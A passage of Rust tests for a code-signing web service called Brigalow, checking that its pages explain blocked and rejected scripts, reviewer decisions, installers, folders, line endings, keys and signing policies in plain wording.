            names.insert(name);
        }
    }
    assert!(
        names.len() >= 11 && names.contains("download-and-run"),
        "{names:?}"
    );
    let help = std::fs::read_to_string(concat!(
        env!("CARGO_MANIFEST_DIR"),
        "/templates/help/not-signed.html"
    ))
    .unwrap();
    for name in names.into_iter().chain(["threat-list"]) {
        let fix = crate::outcome::fix(name).unwrap_or_else(|| panic!("{name} has no advice"));
        assert!(help.contains(fix), "Help says something else about {name}");
    }
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let blocked = page("script-blocked");
    // This one downloads from an address on a threat list, so nobody is told to go and get it.
    assert_eq!(blocked.matches("To fix it:").count(), 1);
    assert!(
        blocked.contains("open the address") && !blocked.contains("Download that code yourself")
    );
    let with = |rules: &[&str]| {
        let (mut listed, _) = sample(Sample::Blocked);
        let one = |rule: &&str| Finding {
            rule: rule.to_string(),
            severity: Severity::High,
            detail: rule.to_string(),
            line: Some(1),
        };
        listed.intake.verdict.as_mut().unwrap().reasons = rules.iter().map(one).collect();
        view(
            developer("scripts"),
            &person("sam"),
            NOW,
            &listed,
            &Reading::default(),
            1,
            &people("sam"),
        )
        .render()
        .unwrap()
    };
    let several = with(&["download-and-run", "syntax-error", "syntax-error"]);
    assert!(several.contains("Download that code yourself"));
    // The same advice isn't repeated.
    assert_eq!(several.matches("To fix it:").count(), 2);
    assert!(!with(&["antivirus", "download-and-run"]).contains("To fix it:"));
    // Changing a macro or a program takes different advice, which is already there.
    for other in ["macro-blocked", "script-signed", "script-review"] {
        assert!(!page(other).contains("To fix it:"), "{other}");
    }
}
#[test]
fn reviewers_see_what_a_script_ran_on_windows() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let windows = page("script-review-windows");
    for text in [
        "What it ran on Windows",
        "Get-Date -Format o",
        "Cannot find any service",
        // It's evidence from the script's own mouth, so it can't be the last word.
        "Read the code too",
    ] {
        assert!(windows.contains(text), "{text}");
    }
    assert!(!page("script-review").contains("What it ran on Windows"));
}
#[test]
fn programs_are_shown_for_what_they_are() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let review = page("installer-review");
    for text in [
        "This installer needs your decision",
        "Check it with the people who made the installer",
        "About this installer",
        "Built by the Tools team",
        "<dt>Product</dt><dd>Sample Tools</dd>",
        "Installs a Windows service, which runs in the background: ExampleAgent",
        "with full control of the computer",
        "Signing the installer doesn\u{2019}t sign the files inside it",
        ">What it runs, line 1</a>",
        "Script CheckSpace",
        "FreeSpace &#60; 500000000",
        ">download it to test</a>",
        "Approve this installer",
        "Brigalow can\u{2019}t run Windows programs",
        "/help/programs#review",
    ] {
        assert!(review.contains(text), "{text}");
    }
    // A program with nothing to list has no empty box where its code would be.
    let program = page("program-review");
    assert!(program.contains("This program needs your decision"));
    assert!(program.contains("Asks for administrator rights"));
    assert!(program.contains("https://labels.example.gov.au/api"));
    let blocked = page("installer-blocked");
    assert!(blocked.contains("Starts PowerShell with a hidden command"));
    assert!(blocked.contains(">What it runs, line 1</a>"));
    for name in [
        "installer-review",
        "installer-own",
        "installer-checking",
        "installer-signed",
        "installer-blocked",
        "program-review",
    ] {
        let html = page(name);
        let text = html.split("<main").nth(1).unwrap().to_lowercase();
        for wrong in [
            "this script",
            "signed script",
            "the script",
            "whole script",
            "sandbox run",
            "macros",
            "of code",
        ] {
            assert!(!text.contains(wrong), "{name}: {wrong}");
        }
    }
    let upload = page("scripts-with-everything");
    assert!(upload.contains(".msi") && upload.contains("Where did it come from?"));
    for other in ["scripts", "scripts-with-macros"] {
        let html = page(other);
        assert!(
            !html.contains(".msi") && !html.contains("Where did it come from?"),
            "{other}"
        );
    }
}
/// AT-AUD-06, AT-AUD-07 and AT-SCR-27: what an auditor or a returning author reads, and what it mustn't suggest.
#[test]
fn at_aud_06_nothing_found_is_not_an_accusation() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let none = page("audit-no-fingerprint");
    assert!(none.contains("That doesn\u{2019}t show that anybody changed what it says."));
    assert!(none.contains("Opening it in Excel and saving it is enough"));
    let rules = page("script-short-lived");
    assert!(rules.contains("was given the Approver role in Brigalow 1 minute before"));
    assert!(rules.contains("That has changed since.") && rules.contains("/audit?show=settings"));
    let mine = page("script-rejected-since");
    assert!(mine.contains("since sent another file with this name"));
    assert!(!page("script-rejected").contains("since-heading"));
    // Every link to the log uses words that the log knows.
    for (name, html) in pages() {
        for link in html.split("/audit?").skip(1) {
            let first = link.split(['=', '"', '&']).next().unwrap();
            assert!(
                ["show", "q", "from", "before"].contains(&first),
                "{name}: {first}"
            );
        }
    }
}
/// AT-FLD-10: a signed script that loads one that isn't signed would stop part way, so the folder says which.
#[test]
fn at_fld_10_a_folder_warns_about_signed_files_that_need_others() {
    let page_named = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let html = page_named("folder-unmet");
    for text in [
        "1 signed file needs one you can\u{2019}t roll out",
        "Loads Month end/Archive/Get-LargeFiles.ps1, which isn\u{2019}t signed (rejected)",
        "stops part way",
    ] {
        assert!(html.contains(text), "{text}\n{html}");
    }
    assert!(page_named("script-needs-another").contains("t roll this out yet"));
    assert!(page_named("audit-spreadsheet").contains("ade a spreadsheet"));
    let hidden = page_named("folder-hidden");
    assert!(hidden.contains("Brigalow can\u{2019}t tell about 1 signed file"));
    assert!(page_named("script-maybe-needs-another").contains("Try this before you roll it out"));
    // AT-FLD-11: an older check may not have kept what it starts, so the page doesn't look complete.
    for (name, texts) in [
        (
            "folder-older",
            [
                "An older version of Brigalow checked 2 of these files",
                "Check them again now",
            ],
        ),
        (
            "folder-older-waiting",
            ["2 being checked again", "deleted its copies"],
        ),
        (
            "script-older",
            [
                "An older version of Brigalow checked this script",
                "It didn\u{2019}t finish",
            ],
        ),
    ] {
        let page = page_named(name);
        assert!(texts.iter().all(|t| page.contains(t)), "{name}");
    }
    assert!(page_named("folder-older-waiting").contains("sandbox is older than this version"));
    assert!(!page_named("folder-older-waiting").contains("again now</button>"));
    assert!(
        page_named("script-older").contains("Not known. Brigalow keeps this since version 1.103")
    );
    // Not when everything is fine, nor while something is still being checked.
    for name in ["folder", "folder-finished"] {
        assert!(!page_named(name).contains("unmet-heading"), "{name}");
    }
}
/// A browser runs a page's scripts together. Two that declared the same name would stop the second one, and nobody would see
/// that. `scripts/accessibility.py` also fails for a page whose scripts stop, in a real browser.
#[test]
fn every_script_keeps_its_names_to_itself() {
    let folder = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("static");
    let files = std::fs::read_dir(folder)
        .unwrap()
        .map(|f| f.unwrap().path());
    let scripts: Vec<_> = files
        .filter(|f| f.extension().is_some_and(|e| e == "js"))
        .collect();
    assert!(scripts.len() >= 7, "{scripts:?}");
    for file in scripts {
        let text = std::fs::read_to_string(&file).unwrap();
        // Everything has to be inside one function: only comments, its first line and its last line start at the edge.
        let edge = |l: &&str| !l.is_empty() && !l.starts_with([' ', '/']);
        let outside: Vec<_> = text.lines().filter(edge).collect();
        assert_eq!(outside, ["(() => {", "})();"], "{}", file.display());
    }
}
/// The page says that the decision will show here, so it has to ask for it. What's finished has nothing to ask.
#[test]
fn pages_that_wait_for_a_reviewer_update_by_themselves() {
    let page_named = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    for (name, ask) in [
        ("script-own", "/scripts/"),
        ("script-review", "/scripts/"),
        ("folder-review", "/folders/"),
    ] {
        let html = page_named(name);
        let asks = html.split("data-ask=\"").nth(1).unwrap_or_default();
        let asks = asks.split('"').next().unwrap();
        assert!(
            asks.contains(ask) && asks.ends_with("/now"),
            "{name}: {asks}"
        );
        // It gets the page only when the answer has changed, not every few seconds.
        assert!(html.contains("hx-trigger=\"news\""), "{name}");
        assert!(!html.contains("hx-trigger=\"every"), "{name}");
        assert!(html.contains("/static/waiting.js"), "{name}");
        assert!(
            html.contains("role=\"status\" popover=\"manual\" data-news"),
            "{name}"
        );
    }
    assert!(page_named("script-own").contains("The decision will show here"));
    // A folder's own heading isn't read out when it changes.
    assert!(page_named("folder-review").contains("role=\"status\" data-news-aloud"));
    // One that's being checked may wait for a reviewer next.
    assert!(page_named("script-checking").contains("/static/waiting.js"));
    for name in ["script-signed", "folder-finished", "script-blocked"] {
        let html = page_named(name);
        let asks = ["data-ask", "waiting.js", "hx-trigger", "data-news-words"];
        assert!(!asks.iter().any(|a| html.contains(a)), "{name}");
    }
}
/// A session lasts an hour, and sending a big folder can take longer.
#[test]
fn a_big_folder_can_be_sent_in_more_than_one_go() {
    let page_named = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    for name in ["folders", "folder", "folder-sending", "folder-stopped"] {
        let html = page_named(name);
        let said = "sign in again and choose the same folder. It carries on where it stopped.";
        assert!(html.contains(said), "{name}");
        assert!(
            html.contains("signed out an hour after you signed in"),
            "{name}"
        );
    }
    // Whoever comes back from signing in can carry on straight away.
    for name in ["folder-sending", "folder-stopped"] {
        assert!(page_named(name).contains("id=\"again\" open"), "{name}");
    }
    assert!(page_named("folder").contains("id=\"again\">"));
}
#[test]
fn folders_say_what_happened_and_never_decide() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let mine = page("folder");
    for text in [
        "1 still being checked",
        "Month end/Archive/Get-LargeFiles.ps1",
        "Download 2 of ",
        "Download the report (.csv)",
        "Send this folder again",
        "Only files that are new, changed or unfinished are sent",
        "Already signed",
        "Brigalow can\u{2019}t sign macros in .xls files",
    ] {
        assert!(mine.contains(text), "{text}");
    }
    // The files' own places in the folder are in the link, so it never gives out different ones later.
    assert!(mine.contains("signed?from=Profiles%2FRemove-StaleProfiles.ps1&to="));
    let review = page("folder-review");
    assert_eq!(review.matches("Waiting for you").count(), 2);
    assert!(!review.contains(">Month end/Get-LargeFiles.ps1<") && !review.contains("Send what"));
    // The script that sends files is only there with its form.
    for name in ["folders", "folders-all", "folder", "folder-review"] {
        let html = page(name);
        assert_eq!(
            html.contains("folder.js"),
            html.contains("data-folder="),
            "{name}"
        );
    }
    // A list has nothing to approve with: that's only on each file's own page.
    for name in ["folder", "folder-review", "folders-all", "approvals-folder"] {
        let html = page(name);
        assert!(
            !html.contains("name=\"decision\"") && !html.contains("/decisions"),
            "{name}"
        );
    }
    let finished = page("folder-finished");
    assert!(finished.contains(">Finished: 3 signed, 0 not signed, 4 not checked<"));
    assert!(!finished.contains("hx-get"));
    // One that stopped part way never looks finished.
    let stopped = page("folder-stopped");
    assert!(stopped.contains("Only 10 of 120 files were sent") && !stopped.contains(">Finished"));
    assert!(page("folder-sending").contains("Sending: 10 of 120 so far"));
    assert!(page("script-from-folder-decided").contains("Review the next file in Finance scripts"));
    assert!(review.contains(">Review the next file</a>"));
    for name in ["folders", "folder", "scripts", "scripts-with-everything"] {
        assert!(page(name).contains("Take out passwords"), "{name}");
    }
    let left_out = page("folder-left-out");
    assert!(
        left_out.contains("Vendor/Setup.ps1")
            && !left_out.contains(">Month end/Get-LargeFiles.ps1<")
    );
    let file = page("script-from-folder");
    assert!(file.contains("From Finance scripts/Print servers/Restart-PrintSpooler.ps1"));
    let queue = page("approvals-folder");
    assert!(queue.contains("folder, 34 files") && queue.contains(">Finance scripts</a>"));
    // Office files are only offered where they're turned on. Otherwise the report just mentions them.
    let endings = |name: &str| {
        let html = page(name);
        let list = html.split("data-endings=\"").nth(1).unwrap().to_string();
        list.split('"').next().unwrap().to_string()
    };
    assert!(
        !endings("folders").contains("xlsm") && endings("folders-with-macros").contains("xlsm")
    );
}
#[test]
fn every_guide_has_something_in_it() {
    for topic in help::TOPICS.iter() {
        let ready = ready(topic.slug);
        let page = help::topic(shell("help"), &person("alex"), topic.slug, ENTRA, ready).unwrap();
        let html = page.render().unwrap();
        assert!(
            html.matches("class=\"panel\"").count() > 1,
            "{}",
            topic.slug
        );
    }
}
#[test]
fn help_puts_your_own_guides_first() {
    let sam = help::index(developer("help"), &person("sam"));
    let slugs = |topics: &[&help::Topic]| topics.iter().map(|t| t.slug).collect::<Vec<_>>();
    assert_eq!(
        slugs(&sam.yours),
        [
            "start",
            "sign-script",
            "not-signed",
            "vs-code",
            "folders",
            "owners",
            "azure-devops",
            "github",
            "macros",
            "programs",
            "email",
            "run-signed",
            "statuses"
        ]
    );
    assert_eq!(
        slugs(&sam.others),
        [
            "review",
            "people",
            "teams",
            "certificate",
            "keys",
            "policies",
            "audit",
            "siem",
            "threats",
            "retention"
        ]
    );
    assert!(help::topic(
        developer("help"),
        &person("sam"),
        "nope",
        ENTRA,
        (None, None)
    )
    .is_none());
    // Someone who signs in another way isn't told to go to Microsoft.
    let other = Provider::new(
        "https://idp.example",
        &[("admins".to_string(), Role::OrgAdmin)].into(),
    );
    let page = users::view(
        administrator("users"),
        &user("Jo Nguyen", &[Role::OrgAdmin], &[], false),
        false,
        None,
        &other,
        Takes::default(),
    );
    let html = page.render().unwrap();
    assert!(
        html.contains("Roles managed in your sign-in service") && html.contains("Group: admins")
    );
    assert!(!html.contains("Entra") && !html.contains("portal.azure.com"));
}
/// Administrators see what they can change, and why they can't change the rest.
#[test]
fn users_page_explains_its_limits() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    // Roles from a group are shown apart, with the way to change them. The rest can be ticked.
    let user = page("user");
    let (from_groups, here) = user.split_once("<fieldset").unwrap();
    for text in [
        "Roles managed in Microsoft Entra ID",
        "<strong>Submitter</strong>",
        "groupId/3f1c2a90-0000-4000-8000-000000000001/",
        "tick Jo Nguyen, then choose <b>Remove</b>",
    ] {
        assert!(from_groups.contains(text), "{text}");
    }
    assert!(!here.contains("value=\"submitter\"") && !here.contains("value=\"key_custodian\""));
    assert!(here.contains("value=\"approver\" checked>") && here.contains("value=\"auditor\">"));
    assert!(here.contains("Other roles you can give here"));
    let list = page("users");
    for text in [
        "Managed in Microsoft Entra ID",
        "Given in Brigalow",
        "Approver given in Brigalow, the rest managed in Microsoft Entra ID",
    ] {
        assert!(list.contains(text), "{text}");
    }
    let many = page("user-too-many-groups");
    assert!(
        many.contains("Lee Park is in too many groups to list")
            && many.contains("more than about 200")
    );
    assert!(!page("user-blocked").contains("too many groups"));
    let blocked = page("user-blocked");
    assert!(
        blocked.contains("<h2>Lee Park is blocked</h2>") && blocked.contains(">Unblock Lee Park<")
    );
    // There's no sign-out button for someone who is blocked, so nothing may say to use it.
    assert!(!blocked.contains("Only sign them out"));
    let limited = page("scripts-limited");
    assert!(
        limited.contains("accept=\".psm1,.psd1\"")
            && limited.contains("You can upload .psm1 and .psd1 files.")
    );
    let overview = page("overview-administrator");
    assert!(
        overview.contains("1 person is waiting for access")
            && overview.contains("Backup isn\u{2019}t getting audit entries")
    );
    let own = page("user-yourself");
    assert!(
        own.contains("change your own access")
            && !own.contains("Save access")
            && !own.contains(">Block<")
    );
    let audit = page("audit-log");
    for text in [
        "Rejected a request",
        "Ticket CHG0031337",
        "Added Submitter. Removed Auditor. Can upload only Modules (.psm1), Module manifests (.psd1).",
        "Reason: \u{201c}Name the servers",
        "Changed access for Sam Riley",
        "Signed in but has no access yet",
    ] {
        assert!(audit.contains(text), "{text}");
    }
}
/// A signed script with Mac or Linux line endings breaks if someone saves it again, so the people who might need to know.
#[test]
fn line_endings_that_break_signatures_are_pointed_out() {
    let has = |page: PageTemplate| {
        let html = page.render().unwrap();
        let notice = html
            .split("id=\"endings-heading\"")
            .nth(1)
            .unwrap_or_default();
        let notice = notice.split("</section>").next().unwrap();
        // It must never talk about a signed copy that nobody will make.
        assert!(!notice.contains("won\u{2019}t stop it being signed") || !html.contains("Blocked"));
        (
            notice.contains("has Mac or Linux line endings"),
            notice.contains("<b>CRLF</b>"),
        )
    };
    // The author hears about it from the start, and can fix it. Alex wrote the one being checked.
    for (kind, author) in [
        (Sample::Checking, "alex"),
        (Sample::Waiting, "sam"),
        (Sample::Signed, "sam"),
        (Sample::Blocked, "sam"),
        (Sample::Rejected, "sam"),
    ] {
        assert_eq!(has(unix(kind, author)), (true, true));
        assert_eq!(has(script(kind, author)), (false, false));
    }
    let why = |kind| unix(kind, "sam").render().unwrap();
    assert!(why(Sample::Signed).contains("Saving the signed copy can stop it running"));
    assert!(why(Sample::Waiting).contains("Saving the signed copy could stop it running"));
    assert!(why(Sample::Rejected).contains("This isn\u{2019}t why it wasn\u{2019}t signed."));
    // Anyone else hears only once there's a signed copy to look after.
    assert_eq!(has(unix(Sample::Signed, "alex")), (true, false));
    for kind in [Sample::Waiting, Sample::Blocked, Sample::Rejected] {
        assert_eq!(has(unix(kind, "alex")), (false, false));
    }
    // One stray line is enough. A script with no line endings at all is safe.
    let (mut listed, content) = sample(Sample::Signed);
    let last = format!("{content}Get-Date\n");
    assert_eq!(has(shown(&listed, &last, "sam")), (true, true));
    assert_eq!(has(shown(&listed, "Get-Date", "sam")), (false, false));
    // Nothing to save, or nothing anyone should save.
    listed.deleted_at = Some(NOW);
    assert_eq!(has(shown(&listed, &last, "sam")), (false, false));
    let (mut listed, _) = sample(Sample::Blocked);
    let verdict = listed.intake.verdict.as_mut().unwrap();
    verdict.reasons[0].rule = "antivirus".into();
    assert_eq!(has(shown(&listed, &last, "sam")), (false, false));
    let mut page = unix(Sample::Signed, "sam");
    page.listed_since = Some(ListedSince {
        why: "It is on a list.".into(),
        at: When(NOW),
        withdrawn: false,
    });
    assert_eq!(has(page), (false, false));
    // Office files and programs aren't text, so this doesn't apply to them.
    assert!(!macros(Sample::Signed, "sam").unix_line_ends);
    // Several at once go to the list, which names them.
    let (_, html) = pages()
        .into_iter()
        .find(|(name, _)| *name == "scripts-line-endings")
        .unwrap();
    assert!(html.contains("Saving the signed copies could stop 2 scripts running"));
    assert!(html.contains("<li>Get-LargeFiles.ps1</li><li>Restart-IIS.ps1</li>"));
}
/// Someone whose script wasn't signed must be able to tell why, who decided, when, and what to do.
#[test]
fn every_ending_says_why_who_when_and_what_next() {
    let page = |name: &str| {
        let (_, html) = pages().into_iter().find(|(n, _)| *n == name).unwrap();
        html
    };
    for (name, expected) in [
        (
            "script-rejected",
            vec![
                "Alex Chen rejected this script",
                "This removes the profiles of service accounts too.",
                "<dt>Rejected by</dt><dd>Alex Chen (alex.chen@example.gov.au)</dd>",
                "upload it again",
            ],
        ),
        (
            "script-rejected-by-you",
            vec!["You rejected this script", "Sam Riley can see your reason"],
        ),
        (
            "script-rejected-before",
            vec![
                "Jo Nguyen rejected this script",
                "No reason was recorded.",
                "Ask Jo Nguyen what needs to change",
            ],
        ),
        (
            "script-blocked",
            vec![
                "Blocked by the automatic checks",
                "Downloads code and runs it",
                "href=\"#L2\"",
                "Nobody can override them",
            ],
        ),
        (
            "script-expired",
            vec!["Nobody made a decision in time.", "Alex Chen or Jo Nguyen"],
        ),
        (
            "script-failed",
            vec!["The sandbox didn\u{2019}t start", "If it happens twice"],
        ),
        (
            "script-unsignable",
            vec![
                "Couldn\u{2019}t finish",
                "set up correctly",
                "Tell your administrator",
            ],
        ),
        (
            "script-approved",
            vec!["<dt>Approved by</dt><dd>Alex Chen", "Use this copy"],
        ),
        (
            "script-signed",
            vec!["They found nothing risky", "Use this copy"],
        ),
        (
            "request-rejected",
            vec![
                "You rejected this file",
                "service accounts too",
                "None given",
            ],
        ),
    ] {
        let html = page(name);
        for text in expected {
            assert!(html.contains(text), "{name}: {text}");
        }
        // The steps under a signed file already say when.
        let when = match name {
            "script-signed" | "script-approved" => "</strong><span><time datetime=\"2026-12-2",
            _ => "<dt>When</dt><dd><time datetime=\"2026-12-2",
        };
        assert!(html.contains(when), "{name}: {when}");
        assert!(!html.contains("Not completed"), "{name}");
        assert!(
            name.starts_with("script-signed")
                || name == "script-approved"
                || html.contains("<dt>Why</dt>"),
            "{name}"
        );
        assert!(html.contains("<dt>What to do next</dt>"), "{name}");
    }
    // Only the person who can act on it is offered another upload, and only when it would help.
    for (name, offered) in [
        ("script-rejected", true),
        ("script-blocked", true),
        ("script-expired", true),
        ("script-failed", true),
        ("script-rejected-by-you", false),
        ("script-unsignable", false),
        ("script-signed", false),
        ("script-own", false),
    ] {
        assert_eq!(page(name).contains(">Upload again<"), offered, "{name}");
    }
    let approvals = page("approvals");
    let (_, past) = approvals.split_once("Recently decided").unwrap();
    assert!(past.contains("You: \u{201c}This removes") && past.contains("Rejected by Jo Nguyen"));
    // A fault is never blamed on a reviewer.
    assert!(!page("script-unsignable").contains("ejected"));
    // Lists carry the reason too, and the groups add up.
    let list = page("scripts");
    assert!(list.contains("Alex Chen: \u{201c}This removes the profiles"));
    let sam = rows("sam");
    let every: usize = Show::EVERY[1..]
        .iter()
        .map(|(show, _, _)| sam.iter().filter(|r| show.includes(&r.status)).count())
        .sum();
    assert_eq!(every, sam.len());
}
#[test]
fn keys_and_policies_pages_say_what_each_thing_does_before_someone_does_it() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let has = |name: &str, texts: &[&str]| {
        let html = page(name);
        for text in texts {
            assert!(html.contains(text), "{name}: {text}");
        }
        // Keys never leave the HSM, and trust is only ever what the operator set up.
        let html = html.to_lowercase();
        for text in ["export", "publicly trusted", "public trust"] {
            assert!(!html.contains(text), "{name}: {text}");
        }
    };
    has(
        "keys",
        &[
            "A certificate ends soon",
            "Expires in 9 days",
            "Renews itself",
            "No certificate yet",
            "with a certificate ending soon",
        ],
    );
    has(
        "key-detail",
        &[
            ">Create certificate request<",
            ">Load certificate<",
            ">Activate key<",
            ">Disable key<",
            "Disable this key for good?",
        ],
    );
    has(
        "key-disabled",
        &[
            ">Retire key<",
            ">Try the HSM again<",
            "This can\u{2019}t be undone",
        ],
    );
    assert!(!page("key-disabled").contains(">Activate key<"));
    has(
        "key-artifact-signing",
        &[">Get the certificate from Artifact Signing<"],
    );
    assert!(!page("key-artifact-signing").contains(">Create certificate request<"));
    // A key that uploads need is a problem. One left behind by an earlier change isn't.
    let off = page("policies-key-off");
    assert_eq!(off.matches(">Disabled</span>").count(), 2);
    assert!(off.contains("<small>Retired</small>") && !off.contains(">Retired</span>"));
    has(
        "key-in-use",
        &[
            "Uploaded files are using this key right now",
            "Disabling it will stop new uploads from being signed",
        ],
    );
    assert!(!page("key-in-use").contains(">In use</span>"));
    assert!(page("key-in-use").contains("<dt>Still to sign</dt><dd>3 requests</dd>"));
    assert!(page("key-in-use").contains("3 requests are still waiting for this key."));
    assert!(!page("key-detail").contains("Still to sign"));
    assert!(page("key-in-use").contains("12 files have none, so they stop working"));
    assert!(page("key-in-use").contains("&timestamp=no\">See them</a>"));
    // Someone who's only a key custodian can't list everyone's files, so nothing sends them to an empty list.
    let key = signing_key(103, KeyState::Active, Purpose::Intake);
    let mut only = key_page(&key, false).with_signed(312, 12);
    only.lists_files = false;
    let only = only.render().unwrap();
    assert!(only
        .contains("It has signed 312 files. An administrator, approver or auditor can list them"));
    assert!(only.contains("12 files have none") && !only.contains("/signed?key="));
    has(
        "policies",
        &[
            "No reviewer",
            "1 approver, within 24 hours",
            "2 of 3 named people, within 24 hours",
            "In use for uploads that pass every check",
            "In use for uploads a person has to approve",
            "You can\u{2019}t change or delete a policy",
            "Alex Nguyen",
            "Open now",
            "2 of 10",
            ">Close window<",
        ],
    );
    // Nothing that can\u{2019}t be undone happens on the first click.
    for (name, button) in [
        ("key-detail", "Disable key"),
        ("key-disabled", "Retire key"),
    ] {
        let html = page(name);
        let (before, _) = html.split_once("role=\"dialog\"").unwrap();
        assert!(before.contains(&format!("type=\"button\" popovertarget=\"stop\">{button}<")));
        assert!(!before.contains("value=\"retire\""));
    }
}
#[test]
fn a_replaced_key_stops_asking_to_be_replaced() {
    let mut key = signing_key(1, KeyState::Active, Purpose::Intake);
    let end = |days: i64| crate::manage::dates(NOW - 1, NOW + days * 86_400, NOW);
    assert_eq!(end(60), ("warn", "Expires in 60 days".to_string(), true));
    assert_eq!(end(61), ("ok", "61 days left".to_string(), false));
    key.chain = vec![crate::manage::tests::cert_der(
        NOW - 86_400,
        NOW + 9 * 86_400,
    )];
    let page = |replaced: &[Uuid]| {
        crate::manage::keys_view(
            administrator("keys"),
            std::slice::from_ref(&key),
            &[],
            None,
            &replaced.iter().copied().collect(),
            &Default::default(),
            false,
            NOW,
            Default::default(),
            None,
        )
    };
    let now = page(&[]);
    assert_eq!((now.expiring_count, now.rows[0].expiry_tone), (1, "warn"));
    let after = page(&[key.key.id]);
    assert_eq!((after.expiring_count, after.rows[0].expiry_tone), (0, ""));
    assert_eq!(after.rows[0].expiry_label, "Expires in 9 days");
}
/// Someone who's never done this sees what's next, and it's gone once files can be signed.
#[test]
fn at_key_09_a_new_site_says_what_is_left_before_anything_can_be_signed() {
    let key = |state| signing_key(1, state, Purpose::Intake);
    let used = [
        (
            key(KeyState::Active).project,
            "uploads".to_string(),
            Uses::AUTOMATIC,
        ),
        (
            key(KeyState::Active).project,
            "uploads-reviewed".to_string(),
            Uses::REVIEWED,
        ),
    ];
    let next = |keys: &[KeyRecord], policies: &[brigalow_core::policy::Policy]| {
        crate::manage::setup_steps(keys, policies, &used, false, false)
            .map(|steps| steps.iter().find(|s| s.now).unwrap().title)
    };
    assert_eq!(next(&[], &[]), Some("Add the key"));
    let get = Some("Get it a certificate");
    assert_eq!(next(&[key(KeyState::Generated)], &[]), get);
    // Loaded, but from an authority that the server doesn't know.
    let mut stranger = key(KeyState::Certified);
    (stranger.trust, stranger.anchor) = (TrustTier::Untrusted, None);
    stranger.chain = vec![vec![1]];
    assert_eq!(next(&[stranger], &[]), get);
    let active = key(KeyState::Active);
    let made = |name| upload_policy(200, name, &active);
    let mut both = [made("uploads"), made("uploads-reviewed")];
    both[1].approval = Some(brigalow_core::approvals::Rule {
        approvers: vec!["role:approver".into()],
        required: 1,
        ttl_seconds: 604_800,
    });
    // Both at once: nobody has to wait until every computer has the certificates. The Overview names one, and that's what
    // stops people from signing.
    let steps = crate::manage::setup_steps(std::slice::from_ref(&active), &[], &used, false, false);
    assert_eq!(
        crate::manage::next_step(&steps.unwrap()),
        Some("make the signing policies that uploads use")
    );
    let steps = crate::manage::setup_steps(&[], &[], &used, false, false);
    assert_eq!(
        crate::manage::next_step(&steps.unwrap()),
        Some("add the key")
    );
    let say = Some("Have your computers trust it");
    let steps = crate::manage::setup_steps(std::slice::from_ref(&active), &[], &used, false, false);
    let now = steps.unwrap().iter().filter(|s| s.now).count();
    assert_eq!(now, 2);
    assert_eq!(next(std::slice::from_ref(&active), &both[..1]), say);
    assert_eq!(next(std::slice::from_ref(&active), &both), None);
    // Somebody turned the wrong one off before anything was signed, and starts again.
    let again = [
        key(KeyState::Disabled),
        signing_key(2, KeyState::Generated, Purpose::Intake),
    ];
    assert_eq!(next(&again, &[]), get);
    // Once anything has been signed, a key that was turned off has a message of its own. So has a second project whose
    // policies aren't there yet. A site where nobody uploads has nothing to set up.
    let steps = crate::manage::setup_steps;
    assert!(steps(&[key(KeyState::Disabled)], &both, &used, true, false).is_none());
    let mut two = used.to_vec();
    two.push((Uuid::from_u128(77), "uploads".into(), Uses::AUTOMATIC));
    assert!(steps(std::slice::from_ref(&active), &both, &two, false, false).is_none());
    assert!(steps(&[], &[], &[], false, false).is_none());
    let microsoft = steps(&[key(KeyState::Generated)], &[], &used, false, true).unwrap();
    assert!(microsoft[1].detail.contains("nothing to send"));
}
/// AT-CERT-04: the people who can do something about it see what happened, what it means and where to go.
#[test]
fn a_key_that_stops_signing_is_the_first_thing_on_the_overview() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let revoked = page("overview-key-revoked");
    let alerts = revoked.split_once("<div class=\"alerts\">").unwrap().1;
    assert!(alerts.trim_start().starts_with(
        "<section class=\"panel\" data-tone=\"bad\" aria-labelledby=\"halt-heading\">"
    ));
    for text in [
        "Nothing can be signed right now",
        "The authority has revoked the signing certificate",
        "Nobody can download what it signed",
        "Ask the authority why",
        ">Open the key</a>",
    ] {
        assert!(revoked.contains(text), "{text}");
    }
    let off = page("overview-key-off-custodian");
    assert!(off.contains("The signing key has been turned off.") && !off.contains("authority has"));
    // Two at once: each is named, with its own reason. One that only waits doesn't hide the other.
    let two = page("overview-two-keys");
    assert!(two.contains("data-tone=\"bad\" aria-labelledby=\"halt-heading\""));
    assert!(two.contains("The signing certificate has expired."));
    assert!(two.contains("<code>00000067</code>") && two.contains("<code>00000068</code>"));
    // Nobody can say. It's never shown as fine, and nothing has failed yet.
    let unsure = page("overview-key-unsure");
    assert!(unsure.contains("data-tone=\"warn\" aria-labelledby=\"halt-heading\""));
    assert!(unsure.contains("can’t tell whether the signing certificate was revoked"));
    assert!(unsure.contains("look at http://pki.example.gov.au/issuing-ca.crl."));
    assert!(!page("overview-administrator").contains("halt-heading"));
    // By itself it's enough to say that somebody is needed.
    let mut alone = HomeTemplate {
        shell: Shell {
            to_admit: 0,
            ..administrator("overview")
        },
        uploads: None,
        ..overview("priya")
    };
    assert!(alone
        .render()
        .unwrap()
        .contains("Nothing needs you right now."));
    alone.halt = halt(&[(103, crate::intake::Stops::Off)]);
    assert!(!alone
        .render()
        .unwrap()
        .contains("Nothing needs you right now."));

    // Keys and Policies say why, and a revoked certificate never has days left.
    let keys = page("keys-revoked");
    assert!(keys.contains("halt-heading") && keys.contains("data-tone=\"bad\">Revoked</span>"));
    assert_eq!(
        keys.matches("<small>Nobody can say if it was revoked</small>")
            .count(),
        1
    );
    let policies = page("policies-revoked");
    assert!(policies.contains("halt-heading"));
    let why = "data-tone=\"bad\">Disabled</span><small>Certificate revoked</small>";
    assert_eq!(policies.matches(why).count(), 2);
}
/// AT-TEAM-20: a key that's off where it's kept is never shown as working, and nobody is told that Brigalow turned it off.
#[test]
